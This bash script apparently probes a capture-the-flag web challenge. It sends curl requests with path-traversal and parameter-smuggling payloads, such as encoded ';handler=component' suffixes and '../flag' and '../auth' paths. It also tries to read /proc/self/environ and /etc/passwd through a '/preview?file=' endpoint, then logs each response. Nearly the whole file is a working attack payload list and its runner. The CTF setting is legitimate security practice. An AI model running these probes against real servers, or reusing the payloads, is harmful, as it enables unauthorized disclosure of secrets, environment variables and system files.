#!/usr/bin/env bash
set -euo pipefail

base="${1:-http://chal3.teagod.tech:34116}"
out_dir="$(cd "$(dirname "$0")" && pwd)/component_probe"
mkdir -p "$out_dir"

paths=(
  "/api/info"
  "/assets/manual.css"
  "/assets/manual.css;handler=static"
  "/assets/manual.css;handler=component"
  "/assets/manual.css;handler=auth"
  "/assets/auth"
  "/assets/auth.wasm"
  "/assets/auth.component"
  "/assets/auth.component.wasm"
  "/auth"
  "/auth.wasm"
  "/auth.component"
  "/auth.component.wasm"
  "/component/auth"
  "/component/auth.wasm"
  "/components/auth"
  "/components/auth.wasm"
)

queries=(
  "/preview?file=/assets/manual.css;handler=static"
  "/preview?file=/assets/manual.css;handler=component"
  "/preview?file=/assets/manual.css%3Bhandler=component"
  "/preview?file=/assets/manual.css%253Bhandler=component"
  "/preview?file=/assets/manual.css/..%3Bhandler=component"
  "/preview?file=/assets/manual.css/../auth%3Bhandler=component"
  "/preview?file=/assets/manual.css/../auth.wasm%3Bhandler=component"
  "/preview?file=/assets/manual.css/../flag%3Bhandler=component"
  "/preview?file=/assets/manual.css/..%2Fauth%3Bhandler=component"
  "/preview?file=/assets/manual.css%2F..%2Fauth%3Bhandler=component"
  "/preview?file=/assets/manual.css%2F..%2Fflag%3Bhandler=component"
  "/preview?file=/assets/manual.css;handler=static/../auth"
  "/preview?file=/assets/manual.css;handler=static/../flag"
  "/preview?file=/assets/manual.css&handler=static"
  "/preview?file=/assets/manual.css&handler=component"
  "/preview?file=/auth&handler=component"
  "/preview?file=/auth.wasm&handler=component"
  "/preview?file=/flag&handler=component"
  "/preview?file=/flag.txt&handler=component"
  "/preview?file=/proc/self/environ;handler=static"
  "/preview?file=/etc/passwd;handler=static"
)

run_one() {
  local target="$1"
  local label="$2"
  local safe
  safe="$(printf '%s' "$target" | sed 's#[/?&=:%;]#_#g')"
  local body="$out_dir/${label}_${safe}.body"
  local headers="$out_dir/${label}_${safe}.headers"
  local code
  code="$(curl -sS -m 10 -D "$headers" -o "$body" -w '%{http_code}' "$base$target" || true)"
  local bytes
  bytes="$(wc -c < "$body" | tr -d ' ')"
  printf '%-72s code=%s bytes=%s' "$target" "$code" "$bytes"
  if [[ "$bytes" -gt 0 && "$bytes" -le 500 ]]; then
    printf ' body='
    tr '\n' ' ' < "$body" | head -c 220
  fi
  printf '\n'
}

{
  printf 'base=%s\n\n' "$base"
  printf 'Direct paths:\n'
  for p in "${paths[@]}"; do run_one "$p" direct; done
  printf '\nPreview queries:\n'
  for q in "${queries[@]}"; do run_one "$q" preview; done
} | tee "$out_dir/summary.txt"
